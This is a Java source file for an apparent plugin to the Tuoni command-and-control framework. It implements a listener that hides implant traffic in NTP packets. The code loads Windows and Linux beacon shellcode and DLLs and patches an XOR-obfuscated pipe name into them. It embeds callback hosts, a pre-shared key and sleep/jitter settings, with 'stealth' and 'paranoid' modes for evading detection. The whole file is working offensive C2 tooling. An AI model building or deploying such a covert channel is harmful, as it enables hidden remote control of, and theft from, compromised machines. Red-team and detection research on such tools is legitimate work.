package com.ntpc2.plugin.listener;

import com.ntpc2.plugin.util.ShellcodeUtil;
import com.shelldot.tuoni.plugin.sdk.command.ExecUnit;
import com.shelldot.tuoni.plugin.sdk.command.ExecUnitType;
import com.shelldot.tuoni.plugin.sdk.common.Architecture;
import com.shelldot.tuoni.plugin.sdk.common.OperatingSystem;
import com.shelldot.tuoni.plugin.sdk.common.PluginIpcType;
import com.shelldot.tuoni.plugin.sdk.common.ShellCodeWithConf;
import com.shelldot.tuoni.plugin.sdk.common.configuration.Configuration;
import com.shelldot.tuoni.plugin.sdk.common.configuration.JsonConfiguration;
import com.shelldot.tuoni.plugin.sdk.common.exceptions.SerializationException;
import com.shelldot.tuoni.plugin.sdk.listener.*;
import com.shelldot.tuoni.plugin.sdk.payload.PayloadType;
import com.fasterxml.jackson.databind.JsonNode;
import com.fasterxml.jackson.databind.ObjectMapper;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;

import java.io.InputStream;
import java.nio.ByteBuffer;
import java.nio.ByteOrder;
import java.nio.charset.StandardCharsets;
import java.security.SecureRandom;
import java.util.Arrays;
import java.util.Set;

public class NtpListener implements ExecUnitListener, ShellcodeListener {

    private static final Logger log = LoggerFactory.getLogger(NtpListener.class);
    private static final SecureRandom RANDOM = new SecureRandom();
    private static final ObjectMapper mapper = new ObjectMapper();

    private static final PayloadType LINUX_X64 =
        PayloadType.of(OperatingSystem.LINUX, Architecture.X64);
    private static final PayloadType WINDOWS_X64 =
        PayloadType.of(OperatingSystem.WINDOWS, Architecture.X64);
    private static final PayloadType WINDOWS_X86 =
        PayloadType.of(OperatingSystem.WINDOWS, Architecture.X86);

    private static final String PIPE_MARKER = "NTP_PIPE_NAME_MARKER_REPLACE_ME_0000000000000000000000000000";

    private final long listenerId;
    private final ListenerContext context;
    private final ListenerPluginContext pluginContext;
    private volatile ListenerStatus status = ListenerStatus.CREATED;

    private String host;
    private String[] hosts;
    private int port = 123;
    private int sleepSec = 5;
    private int sleepRandomSec = 5;
    private int extensionRatio = 40;
    private byte[] psk;

    private NtpServer server;

    public NtpListener(long listenerId, Configuration config,
                       ListenerContext context, ListenerPluginContext pluginContext) {
        this.listenerId = listenerId;
        this.context = context;
        this.pluginContext = pluginContext;
        parseConfiguration(config);
        generatePsk();
    }

    private void generatePsk() {
        psk = new byte[32];
        RANDOM.nextBytes(psk);
        StringBuilder sb = new StringBuilder();
        for (byte b : psk) sb.append(String.format("%02x", b & 0xff));
        log.info("PSK_HEX={}", sb.toString());
        log.info("PSK generated ({} bytes)", psk.length);
    }

    private void parseConfiguration(Configuration config) {
        try {
            String json = switch (config) {
                case JsonConfiguration j -> j.toJSON();
                default -> throw new IllegalArgumentException(
                    "Unsupported config type: " + config.getClass().getSimpleName());
            };
            JsonNode root = mapper.readTree(json);
            this.port = root.path("port").asInt(123);
            this.sleepSec = root.path("sleep").asInt(5);
            this.sleepRandomSec = root.path("sleepRandom").asInt(5);
            this.extensionRatio = Math.max(0, Math.min(100, root.path("extensionRatio").asInt(40)));

            String mode = root.path("mode").asText("");
            switch (mode) {
                case "stealth":
                    this.sleepSec = 30;
                    this.sleepRandomSec = 60;
                    this.extensionRatio = 15;
                    break;
                case "fast":
                    this.sleepSec = 2;
                    this.sleepRandomSec = 2;
                    this.extensionRatio = 80;
                    break;
                case "paranoid":
                    this.sleepSec = 60;
                    this.sleepRandomSec = 120;
                    this.extensionRatio = 10;
                    break;
                default:
                    break;
            }

            if (root.has("sleep")) this.sleepSec = root.path("sleep").asInt(this.sleepSec);
            if (root.has("sleepRandom")) this.sleepRandomSec = root.path("sleepRandom").asInt(this.sleepRandomSec);
            if (root.has("extensionRatio")) this.extensionRatio = Math.max(0, Math.min(100, root.path("extensionRatio").asInt(this.extensionRatio)));

            this.host = root.path("host").asText("0.0.0.0");

            if (root.has("hosts") && root.get("hosts").isArray() && root.get("hosts").size() > 0) {
                JsonNode hostsNode = root.get("hosts");
                java.util.List<String> allHosts = new java.util.ArrayList<>();
                if (!this.host.equals("0.0.0.0") && !this.host.isEmpty()) {
                    allHosts.add(this.host);
                }
                for (int i = 0; i < hostsNode.size(); i++) {
                    String h = hostsNode.get(i).asText();
                    if (!allHosts.contains(h)) {
                        allHosts.add(h);
                    }
                }
                this.hosts = allHosts.toArray(new String[0]);
                this.host = this.hosts[0];
            } else {
                this.hosts = new String[] { this.host };
            }

            log.info("Config: hosts={}, port={}, sleep={}s, jitter={}s, extRatio={}%, mode={}",
                String.join(",", this.hosts), this.port, this.sleepSec, this.sleepRandomSec,
                this.extensionRatio, mode.isEmpty() ? "default" : mode);
        } catch (Exception e) {
            log.error("Failed to parse config", e);
            this.host = "0.0.0.0";
            this.hosts = new String[] { this.host };
        }
    }

    @Override
    public String getInfo() {
        if (hosts != null && hosts.length > 1) {
            return "NTP listener on :" + port + " (failover: " + String.join(", ", hosts) + ")";
        }
        return "NTP listener on " + host + ":" + port;
    }

    @Override
    public ListenerStatus getStatus() { return status; }

    @Override
    public void start() {
        log.info("Starting NTP listener on {}:{}", host, port);
        try {
            server = new NtpServer(port, psk, context);
            server.start();
            status = ListenerStatus.STARTED;
        } catch (Exception e) {
            log.error("Failed to start NTP server", e);
            status = ListenerStatus.STOPPED;
        }
    }

    @Override
    public void stop() {
        log.info("Stopping NTP listener");
        if (server != null) server.stop();
        status = ListenerStatus.STOPPED;
    }

    @Override
    public void delete() {
        stop();
        status = ListenerStatus.DELETED;
    }

    @Override
    public Listener reconfigure(Configuration newConfiguration) {
        parseConfiguration(newConfiguration);
        return this;
    }

    @Override
    public Set<PayloadType> getSupportedPayloadTypes() {
        return Set.of(WINDOWS_X64, WINDOWS_X86, LINUX_X64);
    }

    // --- ShellcodeListener ---

    @Override
    public ShellCodeWithConf generateShellCode(String pipeName, PayloadType type) {
        try {
            String resource;
            if (WINDOWS_X86.equals(type)) {
                resource = "/native/ntp_shellcode_x86.bin";
            } else if (WINDOWS_X64.equals(type)) {
                resource = "/native/ntp_shellcode_x64.bin";
            } else {
                resource = "/native/ntp_beacon_linux_x64.so";
            }

            ByteBuffer code = loadAndPatchShellcode(resource, pipeName);
            return new ShellCodeWithConf(code, serializeConfig(), PluginIpcType.NAMED_PIPE);
        } catch (Exception e) {
            log.error("Failed to generate shellcode for {}", type, e);
            return new ShellCodeWithConf(ByteBuffer.allocate(0), serializeConfig(), PluginIpcType.NAMED_PIPE);
        }
    }

    private ByteBuffer loadAndPatchShellcode(String resourcePath, String pipeName) {
        try (InputStream is = getClass().getResourceAsStream(resourcePath)) {
            if (is == null) {
                log.warn("Shellcode resource not found: {}", resourcePath);
                return ByteBuffer.allocate(0);
            }
            byte[] shellcode = is.readAllBytes();

            byte[] rawMarker = PIPE_MARKER.getBytes();
            byte[] marker = new byte[rawMarker.length];
            for (int i = 0; i < rawMarker.length; i++) marker[i] = (byte)(rawMarker[i] ^ 0xAA);

            byte[] pipeNameBytes = pipeName.getBytes();
            byte[] replacement = new byte[marker.length];
            Arrays.fill(replacement, (byte) 0xAA);
            for (int i = 0; i < Math.min(pipeNameBytes.length, replacement.length); i++)
                replacement[i] = (byte)(pipeNameBytes[i] ^ 0xAA);

            int idx = indexOf(shellcode, marker);
            if (idx >= 0) {
                System.arraycopy(replacement, 0, shellcode, idx, replacement.length);
                log.info("Patched shellcode pipe name at offset {} (pipeName={})", idx, pipeName);
            } else {
                log.warn("Pipe name marker not found in shellcode");
            }

            return ByteBuffer.wrap(shellcode);
        } catch (Exception e) {
            log.error("Failed to load shellcode", e);
            return ByteBuffer.allocate(0);
        }
    }

    // --- ExecUnitListener ---

    @Override
    public Set<ExecUnitType> getSupportedExecUnitTypes(PayloadType payloadType) {
        if (payloadType == null) return Set.of();
        if (getSupportedPayloadTypes().contains(payloadType)) {
            return Set.of(ExecUnitType.NATIVE_LIB);
        }
        return Set.of();
    }

    @Override
    public ExecUnit generateExecUnit(ExecUnitType type, String pipeName, PayloadType payloadType)
            throws SerializationException {
        if (!getSupportedExecUnitTypes(payloadType).contains(type)) {
            throw new SerializationException(
                "Unsupported exec unit type " + type + " for payload " + payloadType);
        }

        String resource;
        String entrypoint;
        if (LINUX_X64.equals(payloadType)) {
            resource = "/native/ntp_beacon_linux_x64.so";
            entrypoint = "run";
        } else if (WINDOWS_X86.equals(payloadType)) {
            resource = "/native/ntp_beacon_win_x86.dll";
            entrypoint = "start";
        } else {
            resource = "/native/ntp_beacon_win_x64.dll";
            entrypoint = "start";
        }

        ByteBuffer code = loadAndPatchShellcode(resource, pipeName);

        return ExecUnit.builder()
            .code(code)
            .type(type)
            .ipcType(PluginIpcType.NAMED_PIPE)
            .configuration(serializeConfig())
            .entrypoint(entrypoint)
            .build();
    }

    @Override
    public ByteBuffer serializeUpdatedConfiguration(Configuration config) {
        return serializeConfig();
    }

    private ByteBuffer serializeConfig() {
        byte[] marker = new byte[] {
            'N', 'T', 'P', 'C', 'F', 'G', 0, 0
        };

        ByteBuffer tlvContent = ByteBuffer.allocate(8192).order(ByteOrder.LITTLE_ENDIAN);

        byte[] hostBytes = host.getBytes();
        tlvContent.put((byte) 0x01);
        tlvContent.putInt(hostBytes.length);
        tlvContent.put(hostBytes);

        tlvContent.put((byte) 0x02);
        tlvContent.putInt(4);
        tlvContent.putInt(port);

        tlvContent.put((byte) 0x03);
        tlvContent.putInt(psk.length);
        tlvContent.put(psk);

        tlvContent.put((byte) 0x04);
        tlvContent.putInt(4);
        tlvContent.putInt(sleepSec * 1000);

        tlvContent.put((byte) 0x05);
        tlvContent.putInt(4);
        tlvContent.putInt(sleepRandomSec * 1000);

        tlvContent.put((byte) 0x06);
        tlvContent.putInt(4);
        tlvContent.putInt(extensionRatio);

        if (hosts != null && hosts.length > 1) {
            StringBuilder sb = new StringBuilder();
            for (int i = 1; i < hosts.length; i++) {
                if (i > 1) sb.append(',');
                sb.append(hosts[i]);
            }
            byte[] altBytes = sb.toString().getBytes();
            tlvContent.put((byte) 0x07);
            tlvContent.putInt(altBytes.length);
            tlvContent.put(altBytes);
        }

        tlvContent.flip();
        int tlvLen = tlvContent.remaining();

        ByteBuffer result = ByteBuffer.allocate(marker.length + 5 + tlvLen)
                                       .order(ByteOrder.LITTLE_ENDIAN);
        result.put(marker);
        result.put((byte) 0x81);
        result.putInt(tlvLen);
        result.put(tlvContent);
        result.flip();
        return result;
    }

    private static int indexOf(byte[] data, byte[] pattern) {
        for (int i = 0; i <= data.length - pattern.length; i++) {
            boolean match = true;
            for (int j = 0; j < pattern.length; j++) {
                if (data[i + j] != pattern[j]) {
                    match = false;
                    break;
                }
            }
            if (match) return i;
        }
        return -1;
    }
}
